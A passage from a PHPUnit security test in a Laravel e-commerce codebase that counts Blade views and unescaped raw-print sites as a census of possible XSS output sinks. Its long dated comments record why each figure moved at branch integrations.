           AND THE ASYMMETRY IS WHY THE RAW BYTES WERE CHECKED RATHER THAN THE STRIPPED SOURCE:
           `scannableFiles()` matches the delimiters WITH COMMENTS IN while `sites()` reads
           comment-stripped source, so a Blade comment merely MENTIONING the raw-print spelling
           moves the file figure and no site figure -- and PHPUnit stops at the first failed
           assertion, so the three figures after it would go unevaluated and the failure would say
           nothing about whether a real raw print had appeared. This view's prose names no
           delimiter. */
        /* 2026-12-06, P04-RET-03: 1,414 -> 1,417. THREE new Blades, and the reason the other three
           figures below did not move is worth one line because it was deliberate. The two account
           PAGES (`front_end/pages/returns.blade.php`, `front_end/pages/rewards.blade.php`) and the
           shared `front_end/pages/partials/account-pagination.blade.php` are the entrance to the
           shopper's returns/exchanges and reward screens, which were reachable from nowhere. Every
           value in all three is printed through `{{ }}`: the only interpolated things are route
           URLs, two translated labels and a paginator's own integers, so there is nothing a raw
           print would be for. `scannableFiles` standing still at 503 is this census's confirmation.
           AND THE DOCBLOCKS WERE WRITTEN WITH THIS CENSUS IN MIND, per the ORD-008 note above: the
           pre-filter reads RAW source, so none of the three spells the unescaped directive out in
           prose -- the two ported fragments they replace the pagination of needed the same care. */
        /* 1,411 -> 1,412 ON 2026-12-06 [`P05-05`, lane L, declared late]: ONE new view,
           `resources/views/analytics/custom-reports.blade.php`, the merchant's saved-report screen. IT
           HOLDS ZERO RAW PRINTS -- and `scannableFiles` standing still at 503 is this census's own
           confirmation of that, so `sites`, `unsafe`, `safe by shape` and the `Form::`/`Html::` figure
           did NOT move and the inventory below needs no entry. DECLARED LATE AND WORTH SAYING WHY: the
           view shipped in a commit whose before-report suite set did not include `tests/Unit/Security`,
           so the lane's own runs were green and this figure was red on the integration head for three
           hours. `tests/Unit/Security` joined that set the same day, by coordinator instruction, for
           exactly this reason. All six figures were then re-measured in ONE pass with a standalone
           probe rather than read off successive failing runs -- PHPUnit stops at the first failing
           `assertSame`, so the five that had not moved would have read as unmeasured: 1,412 / 503 /
           2,380 / 377 / 2,003, `Form::`/`Html::` at 1,907. */
        /* 1,411 -> 1,413 ON 2026-12-06 [`SUPPORT-001` / `IAM-001`, lane I]: TWO new views,
           `resources/views/support_team/index.blade.php` (the merchant's support-team screen) and
           `resources/views/superadmin/operator_staff.blade.php` (the operator's delegated-staff
           screen). BOTH HOLD ZERO RAW PRINTS -- checked rather than assumed, and `scannableFiles`
           standing still at 503 is this census's own confirmation of it -- so `sites`, `unsafe`,
           `safe by shape` and the `Form::`/`Html::` figure did NOT move and the inventory below
           needs no entry. Neither view writes a form with `Form::open()`; both are plain
           `<form method="POST">`, which is why the `Form::`/`Html::` figure is unchanged.
           AND THE RED REACHED THE INTEGRATOR'S DIRECTORY RATHER THAN THE SLICE THAT CAUSED IT,
           which is the hazard CLAUDE.md §3 names: the two views landed in two earlier commits on
           this branch, neither of which ran `tests/Unit/Security`, and this census was found red by
           a LATER slice running it for an unrelated reason. A new Blade file is a census edit. */
        /* 1,413 -> 1,414 ON 2026-12-06 [`SUPPORT-001`, the support QUEUE screen]: ONE new view,
           `resources/views/support_queue/index.blade.php`. IT HOLDS ZERO RAW PRINTS -- checked
           rather than assumed, and `scannableFiles` standing still at 503 is this census's own
           confirmation of it -- so `sites`, `unsafe`, `safe by shape` and the `Form::`/`Html::`
           figure did NOT move and the inventory below needs no entry. Its one form is a plain
           `<form method="POST">` rather than `Form::open()`, which is why the `Form::`/`Html::`
           figure is unchanged. THIS TIME THE SLICE THAT ADDED THE VIEW RAN THIS DIRECTORY, which is
           the habit the paragraph above was written after paying for. */
        /* 1434 -> 1437 ON 2026-12-06 AT THE LANE I MERGE, AND THE THREE ROWS BELOW DID NOT MOVE --
           which is a measurement and not an inference from the count. Three new views arrived:
           `superadmin/operator_staff.blade.php` (`IAM-001`), `support_queue/index.blade.php`
           (`SUPPORT-001`) and `support_team/index.blade.php`. Each was grepped for `{!!`, `<?=`
           and `<?php echo` and each holds ZERO, so the raw-print file count, the raw-print site
           count and the safe-by-shape count are all unchanged and the inventory below needs no
           entry. Worth recording because the arriving branch's own copy of this figure read 1414:
           it was correct about its own tree and three rounds behind this one, so neither side's
           number was the merged tree's and the figure was MEASURED here -- the failure message
           below is literally where 1437 came from. */
        /* 1437 -> 1439 ON 2026-12-06 AT THE LANE `p-c-fulfil` INTEGRATION: TWO new views,
           `resources/views/order/return-queue.blade.php` (`RET-002`, the return-inspection queue)
           and `resources/views/order/shipment-queue.blade.php` (`INV-008`, the dispatch queue).
           Each was grepped for `{!!`, `<?=` and `<?php echo` and each holds ZERO, so the raw-print
           file count (505), the raw-print site count (2382) and the safe-by-shape count did NOT
           move and the inventory below needs no entry. The lane did not touch THIS file, so the
           merge took HEAD's 1437 unchanged; the two new Blade FILES are what moved the measured
           count, which is the "a new Blade file is a census edit" rule two paragraphs up. MEASURED
           on the merged tree, not added up. */
        /* 1,411 -> 1,415 ON 2026-12-06 [`PRD-005` shopper bundles and complements]: FOUR new
           views -- `front_end/pages/bundle-selector.blade.php`, `front_end/partials/`
           `cart-line-bundle.blade.php`, `front_end/partials/cart-bundle-notice.blade.php` and
           `front_end/partials/complement-rail.blade.php`. THREE HOLD ZERO RAW PRINTS AND THE
           FOURTH HOLDS ONE, which is why four figures move here where the two slices above moved
           none: `complement-rail` prints `Product::getProductPrice($ssSuggestedProduct, $store)`,
           the same helper eleven other views already print and the one the three storefront
           product cards use, so it is `V` -- a rendered Blade view -- and it is in the inventory
           below rather than safe by shape. `scannableFiles` 503 -> 504, `sites` 2,380 -> 2,381,
           `unsafe` 377 -> 378 and `V` 34 -> 35 all move by exactly that one site; safe by shape
           and the `Form::`/`Html::` figure do NOT move, which is this census's own confirmation
           that the other three views print nothing raw. Measured, not inferred: the first run of
           this file on the branch named the site and the count in two separate failures. */
        /* 1,415 -> 1,416 ON 2026-12-06 [`CUST-005` shopper favourites without script]: ONE new
           view, `front_end/partials/favourite-toggle.blade.php`, WHICH HOLDS ZERO RAW PRINTS --
           but four figures move all the same, from a DIFFERENT file: `front_end/pages/`
           `wishlist.blade.php` had an EMPTY table container and now prints the favourites
           fragment, so `scannableFiles` 504 -> 505, `sites` 2,381 -> 2,382 and `unsafe` 378 -> 379
           move by that one site, and `V` 35 -> 36 with them. The fragment is
           `front_end/common/wish_list.blade.php` rendered by `WishlistController::wishlist()`, the
           same handler the script fetches it from, so it is `V` for the same reason the price
           helpers are; that view's own prints are sites in this census and it holds none. Safe by
           shape and the `Form::`/`Html::` figure do NOT move, which is this census's own
           confirmation that the new partial's form prints nothing raw -- it is a plain
           `<form method="POST">`, not `Form::open()`. Measured one assertion at a time, not
           inferred. */
        /* NO NEW VIEW, FOUR FIGURES MOVED, 2026-12-06 [`CUST-003` no-script catalogue search]:
           `front_end/pages/product-list.blade.php` already existed and now prints the catalogue
           grid its handler renders, so `bladeFiles` stands still at 1,416 while `scannableFiles`
           505 -> 506, `sites` 2,382 -> 2,383, `unsafe` 379 -> 380 and `V` 36 -> 37 all move by
           that one site. Worth reading beside the two entries above it: a slice can add views and
           move nothing, or add no view and move four figures. The fragment is
           `front_end/pages/product_list_filter.blade.php` through `x-product-card`, whose own
           prints are sites in this census. */
        /* 1,416 -> 1,417 ON 2026-12-06 [`PRD-003` the shopper's personalisation form]: ONE new
           view, `front_end/pages/product-personalisation.blade.php`, AND NOTHING ELSE MOVES.
           It holds ZERO raw prints -- every value in it goes through `{{ }}`, including the one
           inline `style="background-color: {{ ... }}"`, whose value is judged by
           `RichText::cssColor()` before it is ever stored -- and the include it was added to
           (`front_end/pages/product-detail.blade.php`) already printed what it prints, so
           `scannableFiles`, `sites`, `unsafe`, safe-by-shape and the `Form::`/`Html::` figure all
           stand still. Worth reading beside the three entries above: a slice can add a view and
           move one figure, add a view and move four, or add no view and move four. Measured one
           assertion at a time. */
        /* 1,417 -> 1,418 ON 2026-12-06 [`PRD-004` the order's record of what was chosen]: ONE new
           view, `front_end/partials/cart-line-customisation.blade.php`, AND NOTHING ELSE MOVES.
           It holds ZERO raw prints -- the shopper's answer and the merchant's own field label both
           go through `{{ }}`, and its only other content is static text and two ARIA attributes.
           The three basket views it was added to already printed what they print, and the two
           ORDER screens this slice also edited gained only `{{ }}` sites, so `scannableFiles`,
           `sites`, `unsafe`, safe-by-shape and the `Form::`/`Html::` figure all stand still. The
           same reading as the `PRD-003` entry above, which is the point: a partial that escapes
           everything moves exactly one figure. Measured one assertion at a time. */
        /* 1,418 -> 1,419 ON 2026-12-06 [`PRD-006` the placed collection reaches the storefront]:
           ONE new view, `front_end/partials/collection-slot.blade.php`, AND NOTHING ELSE MOVES.
           It holds ZERO raw prints -- the merchant's heading, the product's name and the slot
           attributes all go through `{{ }}` -- and the five templates it was included from (three
           `main_file.blade.php`, the product page and the shop page) gained only `@include`,
           `@push` and `$ssBlocks` entries, no print of any kind. So `scannableFiles`, `sites`,
           `unsafe`, safe-by-shape and the `Form::`/`Html::` figure all stand still, for the third
           consecutive entry -- which is the pattern worth reading: a partial that escapes
           everything moves exactly one figure, however many places include it. */
        /* INTEGRATION (mendel), 2026-12-06, lane `p-a-bundles` [PRD-002..006 bundles,
           personalisation, collections, favourites]: the arriving branch measured 1,419
           bladeFiles / 506 scannableFiles / 2,383 sites from a base of 1,411 -- an honest
           value for ITS tree and wrong for this one, which already stood at 1,439 / 505 /
           2,382 after `p-c-fulfil`. Its eight new views and the existing views it made print
           fragments (`product-list`, `wishlist`) are kept as its own reasoning above. EVERY
           figure below is RE-MEASURED on the merged tree, not summed: do not add a branch's
           delta to another branch's total -- that is the rule this census exists to enforce. */
        /* INTEGRATION (mendel), 2026-12-06, lane `p-b-inv003` [INV-003 stocktake and adjustments]:
           1,448 -> 1,450. Two new views, `resources/views/stocktake/index.blade.php` and
           `resources/views/stocktake/partials/line.blade.php`. Both hold ZERO raw prints -- every
           figure and label goes through `{{ }}` -- so scannableFiles, sites, unsafe, safe-by-shape
           and the `Form::`/`Html::` figure all stand still. The lane's parallel INV-002 binding work
           was dropped at integration in favour of HEAD's, so it contributes no site. RE-MEASURED on
           the merged tree, not summed. */
        /* INTEGRATION 2026-12-06 (lane p-f-storefront): 1,450 -> 1,452. Two new views,
           `resources/views/platform/docs/_video.blade.php` (the Doc Center video-walkthrough
           partial) and `resources/views/setting/review_setting.blade.php` (the review settings
           panel). BOTH HOLD ZERO RAW PRINTS -- every value goes through `{{ }}` -- so
           scannableFiles, sites, unsafe, safe-by-shape and the `Form::`/`Html::` figure all stand
           still from the new files. RE-MEASURED on the merged tree, not summed. */
        /* 1,452 -> 1,450 [2026-12-06, lane p-k-premium integration]: `GAP-523` DELETED two stale
           coupon-form copies rendered by nothing, `resources/views/order/create.blade.php` and
           `order/edit.blade.php` (their absence is pinned by
           `MerchantChoiceInstructionResidualTest::DEAD_VIEWS`). They held ten `Form::`/`Html::`
           raw prints between them, ALL safe by shape, so no `self::INVENTORY` row is lost and
           `unsafe` does not move -- scannableFiles -2, sites -10, safe-by-shape -10 below.
           RE-MEASURED on the merged tree, not summed. */
        /* 1,450 -> 1,454 [2026-12-07, lane p-h-saas integration]: FOUR new views --
           `iam/operator-access.blade.php`, `subscription/index.blade.php`,
           `subscription/invoice.blade.php` and `superadmin/decisions.blade.php`. ALL HOLD ZERO RAW
           PRINTS -- every value goes through `{{ }}` -- so scannableFiles, sites, unsafe and
           safe-by-shape all stand still from the new files. RE-MEASURED on the merged tree, not summed. */
        /* 1,454 -> 1,455 [2026-12-12, Laravel-12 consolidation, PRICE-002 / GAP-186]: ONE new view,
           `resources/views/price_lists/index.blade.php`, the merchant price-list screen. IT HOLDS
           ZERO RAW PRINTS -- READ, not inferred: every value (session flashes, the rows table, the
           two forms, the customer-group note) goes through `{{ }}`, there is no `{!!` or `{{{` in
           the file -- so scannableFiles, sites, unsafe and safe-by-shape all stand still from it.
           Only this count moves. RE-MEASURED on the merged tree, not summed. */
        /* 1,455 -> 1,456 [2026-12-13, lane D, PRICE-006]: ONE new view,
           `resources/views/front_end/partials/price-breakdown.blade.php`, the shopper-facing price
           explanation shared by the product page, the cart and the checkout. IT HOLDS ZERO RAW
           PRINTS -- READ, not inferred: every row label, note and amount goes through `{{ }}` (the
           amounts through `currency_format_with_sym()` inside `<bdi>`), and the file contains no
           `{!!` and no `{{{` -- so scannableFiles, sites, unsafe and safe-by-shape all stand still
           from it. Only this count moves. RE-MEASURED, not summed. */
        /* 1,456 -> 1,462 [2026-12-13, INTEGRATION of eleven lanes]: the two notes above are BOTH
           correct and NEITHER total is, which is what a count does when lanes add views in
           parallel. **AND THE FIRST INTEGRATION FIGURE WRITTEN HERE WAS 1,459, WHICH IS THE
           ARITHMETIC THIS VERY ASSERTION EXISTS TO REFUSE:** 1,455 + lane D's one + lane
           j-support's three = 1,459, and the measured answer is 1,462, because other lanes added
           views this sum knew nothing about. Summing the notes is how every figure in this
           docblock drifted; the message below says *re-measure*, and the one reader who summed
           instead was the integrator. The three extra views hold no raw print either -- the
           completeness limb immediately above passes unchanged, which is what says so -- so
           `scannableFiles`, `sites`, `unsafe` and safe-by-shape all stand still and only this
           count moves. */
        /* 1,462 -> 1,464 [2026-12-15, `PRICE-002`'s MARKETS axis]: two new views,
           `resources/views/store_markets/index.blade.php` (the merchant screen a store names its
           regions on) and `resources/views/front_end/partials/market-switcher.blade.php` (the
           storefront control, included from the three theme headers). BOTH HOLD ZERO RAW PRINTS --
           READ rather than inferred from the completeness limb above being green: every value in
           both goes through `{{ }}`, neither contains `{!!` or `{{{`, and the switcher's inline
           `<script>` interpolates no markup at all (it calls `form.submit()` on a change event).
           So `scannableFiles`, `sites`, `unsafe` and safe-by-shape are all re-measured below rather
           than assumed, and only this count moves. */
        /* 1,464 -> 1,465 [2026-12-16, lane premium-superadmin, `P06-06` slice 4]: ONE new view,
           `resources/views/layouts/includes/store-syria-premium-operator.blade.php` -- the include
           that links the new premium-operator stylesheet, the sibling of
           `layouts/includes/store-syria-ds.blade.php`. IT HOLDS ZERO RAW PRINTS, READ rather than
           inferred from the completeness limb above being green: its whole body is one `<link>`
           whose two values go through `{{ asset(...) }}` and `{{ \App\Support\Ui\DesignSystemAssets::version(...) }}`,
           and it contains no `{!!`, no `{{{` and no `<script>` at all. So `scannableFiles`, `sites`,
           `unsafe` and safe-by-shape all stand still -- each re-measured below rather than assumed
           -- and only this count moves. RE-MEASURED, not summed: `count(Census::bladeFiles())` on
           this tree answers 1,465 directly. THE THREE RECOMPOSED OPERATOR VIEWS OF THAT SLICE ARE
           MODIFICATIONS, NOT ADDITIONS, so they contribute nothing here, which is the half a
           reader of a 400-line diff would expect to move and does not. */
        /* 1,465 -> 1,466 [2026-12-16, integration of the four premium/analysis lanes]: a SECOND
           opt-in stylesheet include, `resources/views/layouts/includes/store-syria-premium.blade.php`
           from lane premium-merchant -- the sibling of the operator one named just above, and the
           same shape. IT HOLDS ZERO RAW PRINTS, READ rather than inferred: its whole body is one
           Blade comment plus one `<link>` whose two values go through `{{ asset(...) }}` and
           `{{ \App\Support\DesignSystemAssets::version(...) }}`; it contains no `{!!`, no `{{{`,
           no `<?=` and no `<script>` (all four spellings counted, all four zero).

           AND THE OTHER FIVE FIGURES WERE RE-MEASURED RATHER THAN ASSUMED TO HOLD -- which is the
           whole point of doing this at integration rather than bumping the one that went red.
           `Census::sites()`, `unsafeByShape()`, `scannableFiles()` and the `Form::`/`Html::` count
           were all run on the merged tree through the REAL stripper: 509, 2,385, 397, 1,988 and
           1,898, every one unmoved. Only this count moves, and it moves by one although the
           integration merged four lanes and 236 files.

           WHY IT WENT RED HERE AND NOT IN ANY LANE: lane premium-superadmin measured 1,465 in its
           own worktree, correctly, because its worktree held ONE of the two new includes; lane
           premium-merchant added the other and ran `tests/Unit/Ui`, `Governance` and three Feature
           directories, not `tests/Unit/Security`. Each lane's figure was right about its own tree
           and wrong about the merge. That is the `tests/Feature/Tenancy` paragraph of CLAUDE.md §3
           arriving at a census whose two contributions are individually invisible. */
        /* 1,466 -> 1,467 [2026-12-18, `P06-06` operator-access recompose]: ONE new view,
           `resources/views/iam/partials/operator-access-card.blade.php` -- the per-account card the
           recomposed operator-access register's two section loops now `@include` so the markup is
           written once. IT HOLDS ZERO RAW PRINTS, READ rather than inferred from the completeness
           limb above being green: every value goes through `{{ }}` and it holds no `{!!`, no `{{{`,
           no `<?=` and no `<script>`. So `scannableFiles`, `sites`, `unsafe` and safe-by-shape all
           stand -- each re-measured below rather than assumed -- and only this count moves.
           RE-MEASURED, not summed. IT WENT RED HERE AND NOT IN THE RECOMPOSE SLICE because that
           slice ran `tests/Unit/Ui`, `Localisation` and the composition census and NOT
           `tests/Unit/Security` -- the out-of-slice shape CLAUDE.md §3 records. The operator-staff
           recompose of the same day rewrote an EXISTING view and added no file, so it is not the
           cause. */
        $this->assertSame(1467, count(Census::bladeFiles($this->root())),
            'the number of Blade files changed. Update the docblock figure AND the J43 report row');
        /* 503 -> 505 ON 2026-12-06 AT INTEGRATION, AND THIS ONE IS NOT ARITHMETIC. Two of the eight
           new views DO hold a raw print, which is the question this census exists for, so both were
           READ rather than inferred from the completeness limb being green:
           `resources/views/emails/marketing-campaign.blade.php:32` and
           `resources/views/marketing/campaigns/show.blade.php:53` each print
           `{!! nl2br(e($body)) !!}`. That is SAFE BY SHAPE and safe for the right reason: `e()`
           escapes the merchant's campaign text FIRST and `nl2br` then adds only `<br />` to an
           already-escaped string. The order is the whole of it -- `e(nl2br($body))` would escape the
           tags it had just inserted and print them, and `nl2br($body)` alone would be the defect
           this file was written to find. So `unsafe` does NOT move, the inventory needs no entry,
           and the completeness limb's green is corroboration rather than evidence. */
        /* 508 -> 509 [2026-12-06, lane p-f-storefront integration]: ONE modified view,
           `resources/views/platform/layout.blade.php`, gained a raw print at :128 --
           `{!! \App\Support\Seo\PlatformSiteStructuredData::forCurrentRequest() !!}`, the platform
           site's JSON-LD block. READ, not inferred: it is SAFE BY SHAPE, matching the
           `PlatformSiteStructuredData::forCurrentRequest(` rule already in `Census::safeShapes()`
           (server-made JSON-LD whose HTML-significant bytes are hex-escaped by
           `PlatformSiteStructuredData::ENCODING`), so `unsafe` does NOT move and the inventory needs
           no entry. The two new views contribute no scannable file. RE-MEASURED, not summed. */
        /* 509 -> 507 [2026-12-06, lane p-k-premium integration]: the two deleted coupon views
           (GAP-523, above) each held a raw print, so both leave this count. RE-MEASURED, not summed. */
        /* 507 -> 508, 2,376 -> 2,381 and NAMED 380 -> 385 [2026-12-13, lane D, P03-A-03 /
           GAP-274 second half]: FIVE new raw prints, each a `storefront_webp_source()` wrap on a
           fixed-width cart-journey thumbnail -- the cart page, the cart drawer, the checkout panel,
           the wishlist line and the complement rail. ALL FIVE take disposition `E`, the same as the
           eight product-surface wraps: the helper escapes every URL it builds with `e()` after
           percent-encoding each segment, pinned by `StorefrontResponsiveImageRendersTest`.
           SAFE-BY-SHAPE THEREFORE HOLDS AT 1,996 -- which is the figure a reader expects to move
           and does not, because `sites` and `named` rose by the same five. That was MEASURED
           rather than predicted: the first version of this note said safe-by-shape went to 2,001
           and `unsafe` held, and the test answered 385. Only ONE file is new to `scannableFiles`
           (`front_end/partials/complement-rail.blade.php`); the other four already held a raw print,
           which is why that figure moves by one while `sites` moves by five. RE-MEASURED, not summed. */
        /* 508 -> 509, 2,388 -> 2,393 and NAMED 392 -> 397 [2026-12-15, GAP-274 viewport-fraction
           half]: FIVE more `storefront_webp_source()` wraps -- the collection page's two grids
           (its featured tile and its tile grid) and one blog card per theme. ALL FIVE take `E`,
           the same disposition as the twenty before them, so safe-by-shape HOLDS AT 1,996 for the
           fourth time running and the `Form::`/`Html::` figure does not move at all. These are the
           first wraps whose `sizes` is a viewport fraction rather than a fixed width; that changes
           what the BROWSER picks and nothing about what the helper escapes. ONE file is new to
           `scannableFiles` -- `front_end/pages/collection-list.blade.php` -- while the three
           blog-card files each already held a raw print, which is again why that figure moves by
           one against five new sites. RE-MEASURED on this tree, not summed. */
        $this->assertSame(509, count(Census::scannableFiles($this->root())),
            'the number of Blade files holding a raw print changed. Update the docblock figure');
        /* 2,380 -> 2,382 ON 2026-12-06 AT INTEGRATION: exactly the two `{!! nl2br(e($body)) !!}`
           sites named beside `scannableFiles` above. Both are safe BY SHAPE, so `unsafe` stays at
           377 and safe-by-shape rises with them. */
        /* 2,385 -> 2,386 [2026-12-06, lane p-f-storefront integration]: the single
           `PlatformSiteStructuredData::forCurrentRequest()` site added at
           `platform/layout.blade.php:128`, safe by shape (see the scannableFiles note above). */
        /* 2,386 -> 2,376 [2026-12-06, lane p-k-premium integration]: the ten `Form::`/`Html::`
           raw prints in the two deleted coupon views (GAP-523, above) -- five per file, every one
           safe by shape, so `unsafe` holds at 380 and safe-by-shape falls by the same ten.
           RE-MEASURED on the merged tree, not summed. */
        /* 2,381 -> 2,387 and NAMED 385 -> 391 [2026-12-13, lane D, P03-A-03 / GAP-274 third half]:
           SIX more `storefront_webp_source()` wraps, on the three themes' home pages -- greentic's
           category icon, brand logo and reviewer avatar, techzonix's category icon and reviewer
           avatar, stylique's reviewer avatar. All six take `E` for the same reason as the thirteen
           before them, so safe-by-shape HOLDS AT 1,996 again and `scannableFiles` does not move at
           all: each of those three files already held a raw print. RE-MEASURED, not summed. */
        /* 2,387 -> 2,388 and NAMED 391 -> 392 [2026-12-13, lane D, same day]: ONE more
           `storefront_webp_source()` wrap, the customer's own order list -- the sixth `h-20 w-20`
           thumbnail, which the cart slice had named as NOT DONE for a reason that measured false.
           `E` again, safe-by-shape HELD at 1,996 once more, `scannableFiles` unmoved (that file
           already held a `ProductVariant::variantlist()` raw print). RE-MEASURED, not summed. */
        /* 2,393 -> 2,384 and SAFE-BY-SHAPE 1,996 -> 1,987 [2026-12-15, ANA-003 (c)]: NINE raw
           prints LEAVE, three from each of `reports/{low,out,most}_stock_status.blade.php`, and
           this is the first entry here whose cause is a de-duplication rather than a deletion --
           no view was removed and no surface lost a badge. Each partial held FOUR
           `{!! \App\Support\DsBadge::render(...) !!}` calls, one per verdict arm (low / out /
           in / unknown), and the three files' bodies were BYTE-IDENTICAL -- measured with `diff`,
           no difference for either pair. The arms moved into
           `App\Support\Reports\StockLevelWords::describe()`, which returns the tone, the label
           and the threshold sentence, so each view now renders ONE call: 4 + 4 + 4 -> 1 + 1 + 1.
           ALL NINE WERE SAFE BY SHAPE and the one that remains is the same shape, matching the
           `App\Support\DsBadge::render(` rule already in `Census::safeShapes()`, so `unsafe`
           HOLDS AT 397, the inventory needs no entry and no disposition changes -- safe-by-shape
           falls by exactly the nine that left. `scannableFiles` does NOT move either: each of the
           three files still holds a raw print, which is the figure a reader expects to fall by
           three and does not. The `Form::`/`Html::` figure is untouched. RE-MEASURED on this
           tree, not summed -- and it was the FULL UNIT SUITE that measured it, not this slice:
           the change that caused it ran `tests/Unit/Reports`, `Metrics`, `Ui`, `Localisation`,
           `tests/Feature/Reports` and `ReportAuthorizationTest` and NOT `tests/Unit/Security`,
           so this census went red exactly as CLAUDE.md's `tests/Feature/Tenancy` paragraph
           predicts for a census outside the slice's own set. It went red DOWNWARD, which is the
           direction nobody watches for: a reader scanning for "did I add an unescaped print"
           would have read a falling count as nothing to answer for. */
        $this->assertSame(2385, count($sites),
            'the number of raw-print sites changed. Update the docblock figure and read the new ones');
        $this->assertSame(397, count($unsafe),
            'the number of sites needing a disposition changed. Update the docblock figure');
        // 2,005 safe by shape on the merged tree: `p-c-fulfil`'s two new sites were both safe (377
        // unmoved then), and lane `p-a-bundles` moved `unsafe` 377 -> 380 (three `V` sites, in the
        // inventory above) while `sites` rose 2,382 -> 2,385, so safe-by-shape held at 2,005.
        // 2,005 -> 2,006 [2026-12-06, lane p-f-storefront integration]: the one safe-by-shape
        // PlatformSiteStructuredData site above; `unsafe` held at 380, so safe-by-shape rose with
        // `sites` 2,385 -> 2,386. RE-MEASURED on the merged tree, not summed.
        // 2,006 -> 1,996 [2026-12-06, lane p-k-premium integration]: the ten safe-by-shape
        // `Form::`/`Html::` sites in the two deleted coupon views (GAP-523); `unsafe` held at 380,
        // so safe-by-shape falls with `sites` 2,386 -> 2,376. RE-MEASURED on the merged tree, not summed.
        // 1,996 -> 1,987 [2026-12-15, ANA-003 (c)]: the nine de-duplicated `DsBadge::render()`
        // sites named beside `sites` above. `unsafe` held at 397, so safe-by-shape falls with
        // `sites` 2,393 -> 2,384. RE-MEASURED, not summed.
        $this->assertSame(1988, count($sites) - count($unsafe), 'safe-by-shape vs named');

        /*
         * And the one safe shape whose figure is quoted: `Form::`/`Html::`. It carries four fifths
         * of the census, so if that rule were wrong it would be the largest error available -- and
         * a quoted figure that nothing checks is the shape CLAUDE.md §4 records drifting eleven
         * times.
         */
        $byForm = 0;

        foreach ($sites as $site) {
            if (preg_match('~^(?:\\\\)?(?:Form|Html)::~', $site['expr']) === 1) {
                $byForm++;
            }
        }

        /* 1,897 -> 1,898 on 2026-12-16: `PRICE-003`'s one new `Form::label`. This figure is NOT in
           the five-figure prose map below -- the docblock says it is "quoted" and no sentence
           spells it -- so this assertion is its only reader, and it moves with `sites` by
           construction whenever the new site is a `Form::` one. */
        $this->assertSame(1898, $byForm, 'the Form::/Html:: figure quoted in the docblock has drifted');
        $this->assertSame(count($unsafe), count(self::INVENTORY), 'inventory size vs measured size');

        /*
         * AND THE PROSE THAT REPEATS THEM, which until 2026-11-30 nothing checked. The comment
         * eight lines above already claimed these figures were safe because they are "quoted three
         * paragraphs above" -- but the assertions compare the MEASUREMENT to a literal, which says
         * nothing about the sentence. A merge proved the gap: the Blade total went 1,357 -> 1,358
         * and the integer assertion reddened while the docblock sentence and the owner-facing table
         * in `docs/security/J43-OUTPUT-ESCAPING-CENSUS.md` both kept the stale figure silently.
         * That is exactly CLAUDE.md's eleven-docblock hazard: a duplicated figure is only safe if
         * something checks it.
         *
         * Scoped to the class docblock, NOT the whole file, because this method's own explanatory
         * comment names the old figures -- a census that reads comments can be satisfied by prose
         * about the thing it measures (CLAUDE.md §3, hit eight times).
         */
        $source   = file_get_contents(__FILE__);
        $docblock = substr($source, 0, (int) strpos($source, 'final class'));
        $report   = file_get_contents($this->root() . '/docs/security/J43-OUTPUT-ESCAPING-CENSUS.md');

        /*
         * DERIVED, NOT RESTATED, and that is a fix rather than a tidy-up. This map used to carry its
         * own five literals, and on 2026-12-03 the first of them had been stale for a day: it
         * asserted that the prose still said `1,370` while the integer assertion above said 1374 and
         * the tree held 1375. Both halves passed. A map of literals checking prose against numbers
         * nothing measures is a third copy of a figure, which is the hazard this very map exists to
         * catch -- so the figures now come from the measurements taken at the top of this method.
         * The prose must still be edited by hand when a count moves, which is the intended cost; what
         * is gone is the possibility of the three disagreeing silently.
         */
        $measured = [
            count(Census::bladeFiles($this->root())) => 'Blade files',
            count(Census::scannableFiles($this->root())) => 'holding a raw print',
            count($sites) => 'raw-print sites',
            count($unsafe) => 'needing a disposition',
            count($sites) - count($unsafe) => 'safe by shape',
        ];

        foreach ($measured as $figure => $what) {
            $spelled = number_format($figure);

            $this->assertStringContainsString($spelled, $docblock,
                "the class docblock no longer quotes the measured figure {$spelled} ({$what})");
            $this->assertStringContainsString($spelled, $report,
                "docs/security/J43-OUTPUT-ESCAPING-CENSUS.md no longer quotes the measured figure {$spelled} ({$what})");
        }

        /*
         * THE WHOLE DISTRIBUTION, not just the blocking half. `docs/security/`
         * `J43-OUTPUT-ESCAPING-CENSUS.md` quotes these numbers to the owner, and a figure a
         * document repeats is only safe if something checks it (CLAUDE.md §4). Asserted as one map
         * so that re-dispositioning a site -- which is a judgement, not a measurement -- cannot
         * happen quietly.
         */
        $byCode = array_count_values(array_values(self::INVENTORY));
        ksort($byCode);

        $this->assertSame(
            ['C' => 59, 'E' => 63, 'F' => 10, 'J' => 30, 'L' => 30, 'M' => 63, 'R' => 19, 'S' => 15, 'T' => 71, 'V' => 37],
            $byCode,
            'the disposition distribution changed. If a site was re-dispositioned, say why in the '
            . 'entry or in NOTES and update the J43 report, which quotes these figures'
        );
    }

    // =============================================================================================
    //  3. THE J43 VERDICT -- the sentence the owner's decision turns on
    // =============================================================================================

    /**
     * THE ANSWER TO THE CENSUS'S QUESTION, as an exact set.
     *
     * While this is non-empty, *"every affected surface escapes on output"* is false and
     * `App\Http\Middleware\XSS`'s strip may not be removed. The set is asserted in BOTH directions,
     * so closing one of these sites fails this test and tells the next workstream that the
     * precondition has moved -- which is the only way a precondition like this stays true.
     */
    public function test_the_surfaces_that_render_input_without_escaping_are_the_known_set(): void
    {
        $blocking = [];

        foreach (self::INVENTORY as $key => $code) {
            if (self::DISPOSITIONS[$code][1]) {
                $blocking[$code][] = $key;
            }
        }

        ksort($blocking);

        $counts = array_map('count', $blocking);

        $this->assertSame(
            ['C' => 59, 'M' => 63, 'R' => 19],
            $counts,
            'the set of surfaces that render typed input without escaping it has changed. If it '
            . 'GREW, something new prints input raw -- read it before anything else. If it SHRANK: '
            . '`X` is already empty, so what is left is the rich-text feature (`R`), code the '
            . 'merchant supplies on purpose (`C`) and the vendored modules (`M`). Those three need '
            . 'an owner disposition, not a view edit; once they have one the strip can go and '
            . 'GAP-370 can close.'
        );

        $this->assertNotSame([], $blocking,
            'EVERY surface now escapes on output, so the J43 precondition is met: remove the strip '
            . 'from App\\Http\\Middleware\\XSS, invert XssStripMutatesMerchantProseTest, and delete '
            . 'the five ->withoutMiddleware(\'xss\') exemptions in routes/web.php');

        $this->assertSame(141, array_sum($counts),
            'the number of such sites changed; the J43 report and GAP-370 quote this figure');
    }

    /**
     * EVERY DOCUMENT THAT QUOTES THE FIGURE QUOTES THE MEASURED ONE.
     *
     * The count of surfaces that render typed input without escaping it is the sentence J43 turns
     * on, so it is repeated in five places: this file's own failure message, the sibling pin, the
